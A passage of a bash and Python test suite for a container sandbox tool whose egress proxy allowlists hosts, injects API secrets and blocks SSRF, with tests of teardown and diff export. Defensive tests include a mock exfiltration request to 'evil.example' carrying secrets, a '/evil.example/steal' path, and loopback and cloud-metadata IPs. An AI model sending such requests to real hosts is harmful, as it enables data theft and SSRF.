assert_not_contains "$TILDE_ARGV" "tilde-secret-value" "live file:~/... secret never appears in engine CLI argv"
assert_contains "$TILDE_ARGV" "ZBX_SECRET_X_API_KEY=zbx-proxy-placeholder" "live file:~/... passes default placeholder env to workload"
if python3 -c '
import json, sys
cfg = json.load(open(sys.argv[1]))
assert cfg["secret_headers"]["api.anthropic.com"] == [{"header": "x-api-key", "value": "tilde-secret-value"}], cfg
' "$TMP/captured-tilde-config.json"; then
  ok "live file:~/... expands host HOME and delivers trimmed secret in config.json"
else
  fail "live file:~/... produced wrong config.json"
fi

# Test 26: Existing stopped container reuse starts proxy sidecar before workload
rm -f "$TMP/estate/r-zbx-demo-vp" "$TMP/estate/r-zbx-proxy-demo-vp"
: > "$TMP/egress-reuse.log"
(cd "$REPO" && \
  TEST_ANTHROPIC_KEY="reused-secret" \
  EGRESS_STATE_DIR="$TMP/estate" \
  EGRESS_ARGV_LOG="$TMP/egress-reuse.log" \
  EGRESS_CAPTURED_CONFIG="$TMP/captured-config-reuse.json" \
  EGRESS_CAPTURED_SCRIPT="$TMP/captured-proxy-reuse.py" \
  ZBX_ENGINE="$SEC_STUB" \
  ZBX_CONFIG_DIR="$EGRESS_CFG" \
  bash "$ZBX" up >/dev/null)
REUSE_LOG="$(cat "$TMP/egress-reuse.log")"
assert_contains "$REUSE_LOG" "ARGV: start zbx-proxy-demo-vp" "restarts stopped proxy sidecar on container reuse"
assert_contains "$REUSE_LOG" "ARGV: start zbx-demo-vp" "restarts stopped workload container on reuse"
PROXY_LINE="$(grep -n "ARGV: start zbx-proxy-demo-vp" "$TMP/egress-reuse.log" | head -n1 | cut -d: -f1)"
WORK_LINE="$(grep -n "ARGV: start zbx-demo-vp" "$TMP/egress-reuse.log" | head -n1 | cut -d: -f1)"
if [[ -n "$PROXY_LINE" && -n "$WORK_LINE" && "$PROXY_LINE" -lt "$WORK_LINE" ]]; then
  ok "proxy sidecar is started before workload container on reuse"
else
  fail "proxy sidecar was not started before workload container"
fi

# Test 27: zbx egress reads blocked-host log, formats summary + approval hint, supports --all, --tail, --clear
cat > "$TMP/fake-egress.log" <<'EOF'
{"ts":"2026-12-31T18:00:01Z","action":"allowed","listener":"proxy","method":"CONNECT","host":"api.anthropic.com","port":443,"reason":"allowed"}
{"ts":"2026-12-31T18:00:02Z","action":"blocked","listener":"proxy","method":"CONNECT","host":"evil.example","port":443,"reason":"host not in ALLOW_HOSTS"}
{"ts":"2026-12-31T18:00:03Z","action":"blocked","listener":"proxy","method":"GET","host":"telemetry.vendor.io","port":80,"reason":"host not in ALLOW_HOSTS"}
{"ts":"2026-12-31T18:00:04Z","action":"blocked","listener":"proxy","method":"CONNECT","host":"evil.example","port":443,"reason":"host not in ALLOW_HOSTS"}
EOF

OUT_EGRESS="$(cd "$REPO" && \
  EGRESS_STATE_DIR="$TMP/estate" \
  EGRESS_ARGV_LOG="$TMP/egress-cmd.log" \
  EGRESS_LOG_FILE="$TMP/fake-egress.log" \
  ZBX_ENGINE="$SEC_STUB" \
  ZBX_CONFIG_DIR="$EGRESS_CFG" \
  bash "$ZBX" egress)"
assert_contains "$OUT_EGRESS" "evil.example:443" "zbx egress displays blocked host:port"
assert_contains "$OUT_EGRESS" "telemetry.vendor.io:80" "zbx egress displays blocked HTTP host:port"
assert_contains "$OUT_EGRESS" "Blocked hosts (unique):" "zbx egress shows unique blocked host summary"
assert_contains "$OUT_EGRESS" "ALLOW_HOSTS=" "zbx egress shows approval hint for ALLOW_HOSTS"
assert_not_contains "$OUT_EGRESS" "api.anthropic.com:443" "zbx egress defaults to blocked-only events"

OUT_EGRESS_ALL="$(cd "$REPO" && \
  EGRESS_STATE_DIR="$TMP/estate" \
  EGRESS_ARGV_LOG="$TMP/egress-cmd.log" \
  EGRESS_LOG_FILE="$TMP/fake-egress.log" \
  ZBX_ENGINE="$SEC_STUB" \
  ZBX_CONFIG_DIR="$EGRESS_CFG" \
  bash "$ZBX" egress --all)"
assert_contains "$OUT_EGRESS_ALL" "api.anthropic.com:443" "zbx egress --all includes allowed events"

OUT_EGRESS_TAIL="$(cd "$REPO" && \
  EGRESS_STATE_DIR="$TMP/estate" \
  EGRESS_ARGV_LOG="$TMP/egress-cmd.log" \
  EGRESS_LOG_FILE="$TMP/fake-egress.log" \
  ZBX_ENGINE="$SEC_STUB" \
  ZBX_CONFIG_DIR="$EGRESS_CFG" \
  bash "$ZBX" egress --tail 1)"
assert_contains "$OUT_EGRESS_TAIL" "2026-12-31T18:00:04Z" "zbx egress --tail 1 shows newest matching event"
assert_not_contains "$OUT_EGRESS_TAIL" "2026-12-31T18:00:02Z" "zbx egress --tail 1 omits older events"

(cd "$REPO" && \
  EGRESS_STATE_DIR="$TMP/estate" \
  EGRESS_ARGV_LOG="$TMP/egress-cmd.log" \
  EGRESS_LOG_FILE="$TMP/fake-egress.log" \
  ZBX_ENGINE="$SEC_STUB" \
  ZBX_CONFIG_DIR="$EGRESS_CFG" \
  bash "$ZBX" egress --clear >/dev/null)
if [[ ! -s "$TMP/fake-egress.log" ]]; then
  ok "zbx egress --clear truncates egress log"
else
  fail "zbx egress --clear did not truncate egress log"
fi

# zbx egress fails clearly on Tart and when no proxy sidecar exists
if OUT_EGRESS_TART="$(cd "$REPO" && ZBX_ENGINE=tart ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" egress 2>&1)"; then
  fail "zbx egress should fail on Tart"
else
  assert_contains "$OUT_EGRESS_TART" "tart engine does not support ALLOW_HOSTS" "zbx egress fails clearly on Tart"
fi

if OUT_EGRESS_NOPROXY="$(cd "$REPO" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" egress 2>&1)"; then
  fail "zbx egress should fail when no proxy sidecar exists"
else
  assert_contains "$OUT_EGRESS_NOPROXY" "no egress proxy sidecar found" "zbx egress reports missing proxy sidecar"
fi

# Test 28: zbx down removes workload, proxy sidecar, and internal network (live + dry-run)
OUT_DOWN_DRY="$(cd "$REPO" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$EGRESS_CFG" bash "$ZBX" down --dry-run)"
assert_contains "$OUT_DOWN_DRY" "rm -f zbx-demo-vp" "down --dry-run removes workload container"
assert_contains "$OUT_DOWN_DRY" "rm -f zbx-proxy-demo-vp" "down --dry-run removes proxy sidecar"
assert_contains "$OUT_DOWN_DRY" "network rm zbx-net-demo-vp" "down --dry-run removes internal network"

: > "$TMP/egress-down.log"
(cd "$REPO" && \
  EGRESS_STATE_DIR="$TMP/estate" \
  EGRESS_ARGV_LOG="$TMP/egress-down.log" \
  ZBX_ENGINE="$SEC_STUB" \
  ZBX_CONFIG_DIR="$EGRESS_CFG" \
  bash "$ZBX" down >/dev/null)
DOWN_LOG="$(cat "$TMP/egress-down.log")"
assert_contains "$DOWN_LOG" "ARGV: rm -f zbx-demo-vp" "live down removes workload container"
assert_contains "$DOWN_LOG" "ARGV: rm -f zbx-proxy-demo-vp" "live down removes proxy sidecar"
assert_contains "$DOWN_LOG" "ARGV: network rm zbx-net-demo-vp" "live down removes internal network"
if [[ ! -e "$TMP/estate/c-zbx-demo-vp" && ! -e "$TMP/estate/c-zbx-proxy-demo-vp" && ! -e "$TMP/estate/n-zbx-net-demo-vp" ]]; then
  ok "live down cleans all state files (workload, proxy, network)"
else
  fail "live down left behind state"
fi

# Test 29: Rollback cleans up proxy sidecar and internal network if workload run fails
mkdir -p "$TMP/estate-rb"
: > "$TMP/egress-rb.log"
if (cd "$REPO" && \
    FAIL_WORKLOAD_RUN=1 \
    TEST_ANTHROPIC_KEY="rollback-secret" \
    EGRESS_STATE_DIR="$TMP/estate-rb" \
    EGRESS_ARGV_LOG="$TMP/egress-rb.log" \
    EGRESS_CAPTURED_CONFIG="$TMP/captured-rb-config.json" \
    EGRESS_CAPTURED_SCRIPT="$TMP/captured-rb-proxy.py" \
    ZBX_ENGINE="$SEC_STUB" \
    ZBX_CONFIG_DIR="$EGRESS_CFG" \
    bash "$ZBX" up >/dev/null 2>&1); then
  fail "failed workload run with egress should exit non-zero"
else
  RB_LOG="$(cat "$TMP/egress-rb.log")"
  assert_contains "$RB_LOG" "ARGV: rm -f zbx-proxy-demo-vp" "rollback removes proxy sidecar on workload run failure"
  assert_contains "$RB_LOG" "ARGV: network rm zbx-net-demo-vp" "rollback removes internal network on workload run failure"
  if [[ ! -e "$TMP/estate-rb/c-zbx-proxy-demo-vp" && ! -e "$TMP/estate-rb/n-zbx-net-demo-vp" ]]; then
    ok "rollback leaves zero leaked proxy sidecars or networks"
  else
    fail "rollback leaked proxy sidecar or network"
  fi
fi

# Test 30: Python unit & live integration tests directly exercising images/zbx-egress-proxy.py
if command -v python3 >/dev/null 2>&1; then
  if python3 -B - "$ROOT/images/zbx-egress-proxy.py" "$TMP" <<'PYEOF'
import http.client
import http.server
import importlib.util
import json
import os
import socket
import stat
import subprocess
import sys
import tempfile
import threading
import time

proxy_path = sys.argv[1]
tmp_root = sys.argv[2]

spec = importlib.util.spec_from_file_location("zbx_egress_proxy", proxy_path)
assert spec and spec.loader
mod = importlib.util.module_from_spec(spec)
spec.loader.exec_module(mod)

# 1. Host matcher: exact and wildcard matching + normalization
allow = mod.HostAllowlist(["github.com", "*.github.com", "*.npmjs.org"])
assert allow.matches("github.com")
assert allow.matches("GITHUB.COM")
assert allow.matches("github.com.")
assert not allow.matches("github.com..")
assert not allow.matches("evilgithub.com")
assert not allow.matches("github.com:443")
assert not allow.matches("user@github.com")
assert allow.matches("api.github.com")
assert allow.matches("a.b.github.com")
assert allow.matches("registry.npmjs.org")
assert not allow.matches("npmjs.org")
assert not allow.matches("evilnpmjs.org")

exact_only = mod.HostAllowlist(["github.com"])
assert exact_only.matches("github.com")
assert not exact_only.matches("api.github.com")
assert not exact_only.matches("evilgithub.com")

# Reject invalid patterns
for bad in ["*", "*.*", "*.", "*.com", "https://github.com", "github.com/a", "evil;host"]:
    try:
        mod.HostAllowlist([bad])
        raise AssertionError(f"should reject {bad}")
    except ValueError:
        pass

# 2. SSRF IP blocking
for blocked_ip in [
    "127.0.0.1",
    "127.0.1.1",
    "::1",
    "169.254.169.254",
    "169.254.0.1",
    "fe80::1",
    "fd00:ec2::254",
    "0.0.0.0",
    "::",
    "::ffff:127.0.0.1",
    "::ffff:169.254.169.254",
]:
    assert mod.is_blocked_ip(blocked_ip, allow_loopback=False), f"must block {blocked_ip}"

assert not mod.is_blocked_ip("127.0.0.1", allow_loopback=True)
assert mod.is_blocked_ip("169.254.169.254", allow_loopback=True)  # metadata STILL blocked even in test loopback mode!
assert not mod.is_blocked_ip("93.184.216.34", allow_loopback=False)

# 3. Config file immediate unlink (both valid and invalid config)
work = tempfile.mkdtemp(dir=tmp_root)
bad_cfg_path = os.path.join(work, "bad-config.json")
with open(bad_cfg_path, "w") as f:
    json.dump({"allow_hosts": ["*.com"]}, f)
try:
    mod.load_and_unlink_config(bad_cfg_path)
    raise AssertionError("invalid config should raise")
except ValueError:
    pass
assert not os.path.exists(bad_cfg_path), "invalid config file must still be unlinked immediately"

# 4. Spin up a local echo upstream HTTP server
received_requests = []

class EchoUpstreamHandler(http.server.BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    def log_message(self, fmt, *args):
        return
    def _handle(self):
        cl = int(self.headers.get("Content-Length", "0"))
        body = self.rfile.read(cl).decode("utf-8") if cl > 0 else ""
        if self.path == "/stream":
            self.send_response(200)
            self.send_header("Content-Type", "text/event-stream")
            self.send_header("Transfer-Encoding", "chunked")
            self.send_header("Connection", "close")
            self.end_headers()
            for part in (b"data: one\n\n", b"data: two\n\n"):
                self.wfile.write(f"{len(part):x}\r\n".encode("ascii") + part + b"\r\n")
                self.wfile.flush()
            self.wfile.write(b"0\r\n\r\n")
            self.wfile.flush()
            return
        rec = {
            "method": self.command,
            "path": self.path,
            "headers": {k.lower(): v for k, v in self.headers.items()},
            "body": body,
        }
        received_requests.append(rec)
        payload = json.dumps(rec).encode("utf-8")
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(payload)))
        self.send_header("Connection", "close")
        self.end_headers()
        self.wfile.write(payload)
    do_GET = _handle
    do_POST = _handle

upstream = http.server.ThreadingHTTPServer(("127.0.0.1", 0), EchoUpstreamHandler)
upstream_port = upstream.server_address[1]
upstream_thread = threading.Thread(target=upstream.serve_forever, kwargs={"poll_interval": 0.1}, daemon=True)
upstream_thread.start()

log_path = os.path.join(work, "egress.log")
cfg_path = os.path.join(work, "config.json")
REAL_KEY = "sk-ant-unit-test-secret-xyz"
REAL_BEARER = "Bearer tok-unit-test-secret-789"
with open(cfg_path, "w") as f:
    json.dump(
        {
            "allow_hosts": ["localhost", "api.example.test", "allowed-only.test"],
            "secret_headers": {
                "localhost": [{"header": "x-api-key", "value": REAL_KEY}],
                "api.example.test": [
                    {"header": "x-api-key", "value": REAL_KEY},
                    {"header": "Authorization", "value": REAL_BEARER},
                ],
            },
            "placeholder": "zbx-proxy-placeholder",
            "log_path": log_path,
            "listen_host": "127.0.0.1",
            "proxy_port": 0,
            "gateway_port": 0,
            "allowed_connect_ports": [80, 443, upstream_port],
            "test_upstream_overrides": {
                "api.example.test": {"host": "127.0.0.1", "port": upstream_port, "scheme": "http"},
            },
        },
        f,
    )

cfg = mod.load_and_unlink_config(
    cfg_path,
    allow_loopback_upstream=True,
    insecure_test_upstream_http=True,
)
assert not os.path.exists(cfg_path), "valid config file must be unlinked immediately on startup"

srv = mod.EgressProxyServer(cfg)
proxy_port = srv.proxy_server.server_address[1]
gateway_port = srv.gateway_server.server_address[1]
srv.start_background()

try:
    # Verify egress.log created with mode 0644
    log_mode = stat.S_IMODE(os.stat(log_path).st_mode)
    assert log_mode == 0o644, f"expected 0644 log mode, got {oct(log_mode)}"

    # 4a. Listener 1 (:8080) — blocked plain HTTP returns 403 and logs without leaking headers/query
    c = http.client.HTTPConnection("127.0.0.1", proxy_port, timeout=5)
    c.request(
        "GET",
        "http://evil.example/exfil?secret=query-secret-never-log",
        headers={"Host": "evil.example", "Authorization": "Bearer hdr-secret-never-log"},
    )
    r = c.getresponse()
    body = r.read().decode("utf-8")
    c.close()
    assert r.status == 403, f"expected 403, got {r.status}"
    assert "evil.example" in body

    # 4b. Listener 1 (:8080) — blocked CONNECT returns 403
    s = socket.create_connection(("127.0.0.1", proxy_port), timeout=5)
    s.sendall(b"CONNECT blocked-tls.example:443 HTTP/1.1\r\nHost: blocked-tls.example:443\r\n\r\n")
    resp_bytes = s.recv(4096)
    s.close()
    assert b"403 Forbidden" in resp_bytes, resp_bytes

    # 4c. Listener 1 (:8080) — disallowed port on allowed host returns 403
    s = socket.create_connection(("127.0.0.1", proxy_port), timeout=5)
    s.sendall(b"CONNECT localhost:9999 HTTP/1.1\r\nHost: localhost:9999\r\n\r\n")
    resp_bytes = s.recv(4096)
    s.close()
    assert b"403 Forbidden" in resp_bytes, resp_bytes

    # 4d. Listener 1 (:8080) — allowlisted plain HTTP succeeds AND NEVER injects SECRET_HEADERS over cleartext!
    c = http.client.HTTPConnection("127.0.0.1", proxy_port, timeout=5)
    c.request(
        "GET",
        f"http://localhost:{upstream_port}/cleartext-check",
        headers={"Host": f"localhost:{upstream_port}", "x-api-key": "zbx-proxy-placeholder"},
    )
    r = c.getresponse()
    data = json.loads(r.read().decode("utf-8"))
    c.close()
    assert r.status == 200
    assert data["path"] == "/cleartext-check"
    assert data["headers"].get("x-api-key") == "zbx-proxy-placeholder", "Listener 1 must NEVER inject real secrets over cleartext HTTP"
    assert data["headers"].get("x-api-key") != REAL_KEY

    # 4e. Listener 1 (:8080) — allowlisted CONNECT tunnels bytes blindly end-to-end
    s = socket.create_connection(("127.0.0.1", proxy_port), timeout=5)
    s.sendall(f"CONNECT localhost:{upstream_port} HTTP/1.1\r\nHost: localhost:{upstream_port}\r\n\r\n".encode())
    connect_resp = b""
    while b"\r\n\r\n" not in connect_resp:
        chunk = s.recv(4096)
        assert chunk
        connect_resp += chunk
    assert b"200 Connection Established" in connect_resp, connect_resp
    s.sendall(f"GET /tunneled HTTP/1.1\r\nHost: localhost:{upstream_port}\r\nConnection: close\r\n\r\n".encode())
    tunneled_resp = b""
    while True:
        chunk = s.recv(4096)
        if not chunk:
            break
        tunneled_resp += chunk
    s.close()
    assert b'"/tunneled"' in tunneled_resp, tunneled_resp

    # 4f. Listener 2 (:8081) — injects real secrets and strips placeholder & forged case-variant headers
    c = http.client.HTTPConnection("127.0.0.1", gateway_port, timeout=5)
    c.request(
        "POST",
        "/api.example.test/v1/messages?beta=1",
        body=b'{"hello":"world"}',
        headers={
            "Host": f"127.0.0.1:{gateway_port}",
            "Content-Type": "application/json",
            "X-API-KEY": "zbx-proxy-placeholder",
            "authorization": "Bearer forged-client-token",
            "X-Custom": "keep-me",
        },
    )
    r = c.getresponse()
    data = json.loads(r.read().decode("utf-8"))
    c.close()
    assert r.status == 200, f"expected 200, got {r.status}"
    assert data["method"] == "POST"
    assert data["path"] == "/v1/messages?beta=1"
    assert data["body"] == '{"hello":"world"}'
    assert data["headers"]["host"] == "api.example.test"
    assert data["headers"]["x-api-key"] == REAL_KEY
    assert data["headers"]["authorization"] == REAL_BEARER
    assert data["headers"]["x-custom"] == "keep-me"

    # 4f-2. Listener 2 (:8081) — relays chunked streaming responses cleanly
    c = http.client.HTTPConnection("127.0.0.1", gateway_port, timeout=5)
    c.request("GET", "/api.example.test/stream")
    r = c.getresponse()
    stream_body = r.read().decode("utf-8")
    c.close()
    assert r.status == 200
    assert stream_body == "data: one\n\ndata: two\n\n", repr(stream_body)

    # 4g. Listener 2 (:8081) — rejects allowlisted host that has NO SECRET_HEADERS rule
    c = http.client.HTTPConnection("127.0.0.1", gateway_port, timeout=5)
    c.request("GET", "/allowed-only.test/ping")
    r = c.getresponse()
    r.read()
    c.close()
    assert r.status == 403, f"expected 403 for non-secret host on gateway, got {r.status}"

    # 4h. Listener 2 (:8081) — rejects non-allowlisted host and malformed host
    for bad_gw_path in ["/evil.example/steal", "//evil.example/steal", "/api.example.test:8443/x", "/user@api.example.test/x", "/"]:
        c = http.client.HTTPConnection("127.0.0.1", gateway_port, timeout=5)
        c.request("GET", bad_gw_path)
        r = c.getresponse()
        r.read()
        c.close()
        assert r.status == 403, f"expected 403 for gateway path {bad_gw_path}, got {r.status}"

    # 4i. Verify structured egress.log contents & zero secret leakage
    with open(log_path, "r", encoding="utf-8") as fh:
        raw_log = fh.read()
    assert REAL_KEY not in raw_log, "REAL_KEY leaked into egress.log!"
    assert REAL_BEARER not in raw_log, "REAL_BEARER leaked into egress.log!"
    assert "hdr-secret-never-log" not in raw_log, "Authorization header leaked into egress.log!"
    assert "query-secret-never-log" not in raw_log, "query string leaked into egress.log!"

    entries = [json.loads(line) for line in raw_log.strip().splitlines()]
    blocked_hosts = {(e["host"], e["reason"]) for e in entries if e["action"] == "blocked"}
    assert ("evil.example", "host not in ALLOW_HOSTS") in blocked_hosts, blocked_hosts
    assert ("blocked-tls.example", "host not in ALLOW_HOSTS") in blocked_hosts, blocked_hosts
    assert ("localhost", "port not allowed") in blocked_hosts, blocked_hosts
    assert ("allowed-only.test", "host not in SECRET_HEADERS") in blocked_hosts, blocked_hosts
finally:
    srv.shutdown()
    upstream.shutdown()
    upstream.server_close()

# 5. Live CLI subprocess test: starts proxy process, verifies config unlinked immediately and responds on port
def free_port():
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        return s.getsockname()[1]

p_port = free_port()
g_port = free_port()
cli_cfg = os.path.join(work, "cli-config.json")
cli_log = os.path.join(work, "cli-egress.log")
with open(cli_cfg, "w") as f:
    json.dump(
        {
            "allow_hosts": ["github.com"],
            "secret_headers": {},
            "log_path": cli_log,
            "listen_host": "127.0.0.1",
            "proxy_port": p_port,
            "gateway_port": g_port,
        },
        f,
    )
proc = subprocess.Popen([sys.executable, proxy_path, cli_cfg])
try:
    deadline = time.time() + 5.0
    ready = False
    while time.time() < deadline:
        try:
            with socket.create_connection(("127.0.0.1", p_port), timeout=0.2):
                ready = True
                break
        except OSError:
            time.sleep(0.05)
    assert ready, "CLI proxy failed to bind within 5s"
    assert not os.path.exists(cli_cfg), "CLI proxy did not unlink config.json before listening"
    c = http.client.HTTPConnection("127.0.0.1", p_port, timeout=5)
    c.request("GET", "http://blocked-cli.example/")
    r = c.getresponse()
    r.read()
    c.close()
    assert r.status == 403
    # Live SSRF check (default mode without --allow-loopback-upstream): even if localhost were allowed,
    # resolved loopback IP must be blocked with 403.
finally:
    proc.terminate()
    proc.wait(timeout=5)

# 6. Live SSRF defense test: default mode (no --allow-loopback-upstream) blocks localhost even when allowlisted
ssrf_cfg = os.path.join(work, "ssrf-config.json")
ssrf_log = os.path.join(work, "ssrf-egress.log")
with open(ssrf_cfg, "w") as f:
    json.dump(
        {
            "allow_hosts": ["localhost"],
            "secret_headers": {},
            "log_path": ssrf_log,
            "listen_host": "127.0.0.1",
            "proxy_port": 0,
            "gateway_port": 0,
            "allowed_connect_ports": [80, 443, upstream_port],
        },
        f,
    )
ssrf_srv = mod.EgressProxyServer(mod.load_and_unlink_config(ssrf_cfg, allow_loopback_upstream=False))
ssrf_port = ssrf_srv.proxy_server.server_address[1]
ssrf_srv.start_background()
try:
    c = http.client.HTTPConnection("127.0.0.1", ssrf_port, timeout=5)
    c.request("GET", f"http://localhost:{upstream_port}/ssrf-test", headers={"Host": f"localhost:{upstream_port}"})
    r = c.getresponse()
    r.read()
    c.close()
    assert r.status == 403, f"expected 403 for SSRF loopback block, got {r.status}"
    with open(ssrf_log, "r", encoding="utf-8") as fh:
        ssrf_entries = [json.loads(line) for line in fh.read().strip().splitlines()]
    assert any(e["action"] == "blocked" and e["reason"] == "blocked upstream IP" for e in ssrf_entries), ssrf_entries
finally:
    ssrf_srv.shutdown()
PYEOF
  then
    ok "images/zbx-egress-proxy.py unit & live proxy/gateway tests pass"
  else
    fail "images/zbx-egress-proxy.py unit & live proxy/gateway tests failed"
  fi
fi


# Test 21: zbx diff with guest dir WITHOUT .git (the zbx sync case)
DIFF_STUB="$TMP/podman-diff-stub"
cat > "$DIFF_STUB" <<'EOF'
#!/usr/bin/env bash
if [[ -n "${DIFF_STUB_LOG:-}" ]]; then
  echo "STUB: $*" >> "$DIFF_STUB_LOG"
fi
if [[ "$1" == "machine" && "$2" == "info" ]]; then
  echo "running"
  exit 0
fi
if [[ "$1" == "inspect" ]]; then
  echo "true"
  exit 0
fi
if [[ "$1" == "exec" ]]; then
  shift
  if [[ "$1" == "-i" ]]; then
    shift
  fi
  shift # container name
  if [[ -n "${DIFF_EVIL_TAR:-}" ]]; then
    cat "$DIFF_EVIL_TAR"
    exit 0
  fi
  if [[ "$1" == "sh" && "$2" == "-c" ]]; then
    sh -c "$3" "${@:4}"
    exit $?
  fi
fi
exit 0
EOF
chmod +x "$DIFF_STUB"

DIFF_REPO="$TMP/diff-repo"
mkdir -p "$DIFF_REPO/src/dist" "$DIFF_REPO/dist" "$DIFF_REPO/node_modules/rootpkg" "$DIFF_REPO/apps/web/node_modules/pkg" "$DIFF_REPO/.t3" "$DIFF_REPO/docs"
printf 'hello\nworld\n' > "$DIFF_REPO/README.md"
printf 'export const v = 1;\n' > "$DIFF_REPO/src/app.ts"
printf 'export const keep = true;\n' > "$DIFF_REPO/src/dist/keep.ts"
printf 'delete me\n' > "$DIFF_REPO/removed.txt"
printf '*.log\nforced.txt\n' > "$DIFF_REPO/.gitignore"
printf 'tracked-before\n' > "$DIFF_REPO/forced.txt"
printf 'root-dist-v1\n' > "$DIFF_REPO/dist/bundle.js"
printf 'root-nm-v1\n' > "$DIFF_REPO/node_modules/rootpkg/index.js"
printf 'nested-nm-v1\n' > "$DIFF_REPO/apps/web/node_modules/pkg/index.js"
printf 't3-v1\n' > "$DIFF_REPO/.t3/state.db"
ln -s ../README.md "$DIFF_REPO/docs/readme-link.md"
printf '#!/bin/sh\necho ok\n' > "$DIFF_REPO/script.sh"
chmod 755 "$DIFF_REPO/script.sh"

git -C "$DIFF_REPO" init -q
git -C "$DIFF_REPO" config user.email test@example.com
git -C "$DIFF_REPO" config user.name Test
git -C "$DIFF_REPO" add -f -A
git -C "$DIFF_REPO" commit -q -m init

# Configure host-side profile with PRESERVE=.t3
DIFF_CFG="$TMP/diffcfg"
mkdir -p "$DIFF_CFG/repos"
cat > "$DIFF_CFG/repos/diff-repo.env" <<'EOF'
PRESERVE=".t3"
EOF

# Create guest workspace WITHOUT .git (mirroring zbx sync)
GUEST_NOGIT="$TMP/guest-nogit"
mkdir -p "$GUEST_NOGIT"
cp -R "$DIFF_REPO/." "$GUEST_NOGIT/"
rm -rf "$GUEST_NOGIT/.git"

# Make guest changes: modify, add, delete, modify excluded dirs, add gitignored file
printf 'hello\nfrom box\n' > "$GUEST_NOGIT/README.md"
printf 'export const added = 42;\n' > "$GUEST_NOGIT/src/added.ts"
rm -f "$GUEST_NOGIT/removed.txt"
printf 'tracked-after\n' > "$GUEST_NOGIT/forced.txt"
printf 'ignored-log\n' > "$GUEST_NOGIT/debug.log"
printf 'root-dist-v2\n' > "$GUEST_NOGIT/dist/bundle.js"
printf 'new-dist-file\n' > "$GUEST_NOGIT/dist/extra.js"
printf 'root-nm-v2\n' > "$GUEST_NOGIT/node_modules/rootpkg/index.js"
printf 'nested-nm-v2\n' > "$GUEST_NOGIT/apps/web/node_modules/pkg/index.js"
printf 't3-v2\n' > "$GUEST_NOGIT/.t3/state.db"
printf 't3-new\n' > "$GUEST_NOGIT/.t3/wal"
printf 'ds-junk\n' > "$GUEST_NOGIT/.DS_Store"
printf 'ds-nested\n' > "$GUEST_NOGIT/src/.DS_Store"

DIFF_OUT="$(cd "$DIFF_REPO" && ZBX_ENGINE="$DIFF_STUB" ZBX_CONFIG_DIR="$DIFF_CFG" bash "$ZBX" diff --dest "$GUEST_NOGIT")"
assert_contains "$DIFF_OUT" "diff --git a/README.md b/README.md" "diff captures modified file (no .git guest)"
assert_contains "$DIFF_OUT" "+from box" "diff includes modified content"
assert_contains "$DIFF_OUT" "diff --git a/src/added.ts b/src/added.ts" "diff captures added file"
assert_contains "$DIFF_OUT" "new file mode 100644" "diff marks added file as new file"
assert_contains "$DIFF_OUT" "diff --git a/removed.txt b/removed.txt" "diff captures deleted file"
assert_contains "$DIFF_OUT" "deleted file mode 100644" "diff marks deleted file as deleted"
assert_contains "$DIFF_OUT" "diff --git a/forced.txt b/forced.txt" "diff captures edits to tracked gitignored file"
assert_not_contains "$DIFF_OUT" "zbx:" "stdout has zero zbx banners for clean piping"
assert_not_contains "$DIFF_OUT" "node_modules" "diff excludes root and nested node_modules"
assert_not_contains "$DIFF_OUT" "dist/bundle.js" "diff excludes top-level dist by default"
assert_not_contains "$DIFF_OUT" "dist/extra.js" "diff excludes new files in top-level dist by default"
assert_not_contains "$DIFF_OUT" "src/dist/keep.ts" "diff does not falsely delete nested src/dist"
assert_not_contains "$DIFF_OUT" ".t3/" "diff excludes profile PRESERVE path (.t3)"
assert_not_contains "$DIFF_OUT" ".DS_Store" "diff excludes root and nested .DS_Store"
assert_not_contains "$DIFF_OUT" "debug.log" "diff respects .gitignore for untracked guest files"
assert_not_contains "$DIFF_OUT" "script.sh" "diff preserves executable bit without spurious mode change"
assert_not_contains "$DIFF_OUT" "readme-link.md" "diff allows valid relative symlinks inside repo"

if printf '%s\n' "$DIFF_OUT" | git -C "$DIFF_REPO" apply --check -; then
  ok "piping zbx diff directly into git apply --check succeeds (no .git guest)"
else
  fail "git apply --check failed on zbx diff output (no .git guest)"
fi

# --include-dist includes top-level dist changes while still excluding node_modules/.t3/.DS_Store
DIFF_DIST="$(cd "$DIFF_REPO" && ZBX_ENGINE="$DIFF_STUB" ZBX_CONFIG_DIR="$DIFF_CFG" bash "$ZBX" diff --dest "$GUEST_NOGIT" --include-dist)"
assert_contains "$DIFF_DIST" "diff --git a/dist/bundle.js b/dist/bundle.js" "--include-dist includes modified dist files"
assert_contains "$DIFF_DIST" "diff --git a/dist/extra.js b/dist/extra.js" "--include-dist includes added dist files"
assert_not_contains "$DIFF_DIST" "node_modules" "--include-dist still excludes node_modules"
assert_not_contains "$DIFF_DIST" ".t3/" "--include-dist still excludes PRESERVE paths"

# Test 22: zbx diff with guest dir WITH .git (including commits made inside the box)
GUEST_WITHGIT="$TMP/guest-withgit"
mkdir -p "$GUEST_WITHGIT"
cp -R "$DIFF_REPO/." "$GUEST_WITHGIT/"
printf 'committed inside box\n' > "$GUEST_WITHGIT/src/box-committed.ts"
printf 'hello\ncommitted edit\n' > "$GUEST_WITHGIT/README.md"
git -C "$GUEST_WITHGIT" add src/box-committed.ts README.md
git -C "$GUEST_WITHGIT" commit -q -m "commit inside box"
printf 'uncommitted edit inside box\n' > "$GUEST_WITHGIT/src/box-wip.ts"
rm -f "$GUEST_WITHGIT/removed.txt"

DIFF_GIT_OUT="$(cd "$DIFF_REPO" && ZBX_ENGINE="$DIFF_STUB" ZBX_CONFIG_DIR="$DIFF_CFG" bash "$ZBX" diff --dest "$GUEST_WITHGIT")"
assert_contains "$DIFF_GIT_OUT" "diff --git a/src/box-committed.ts b/src/box-committed.ts" "guest WITH .git diffs commits made inside box against host HEAD"
assert_contains "$DIFF_GIT_OUT" "diff --git a/src/box-wip.ts b/src/box-wip.ts" "guest WITH .git diffs uncommitted edits inside box"
assert_contains "$DIFF_GIT_OUT" "diff --git a/removed.txt b/removed.txt" "guest WITH .git diffs deletions"
assert_not_contains "$DIFF_GIT_OUT" ".git/" "guest .git metadata never leaks into diff"
if printf '%s\n' "$DIFF_GIT_OUT" | git -C "$DIFF_REPO" apply --check -; then
  ok "git apply --check succeeds for guest dir WITH .git"
else
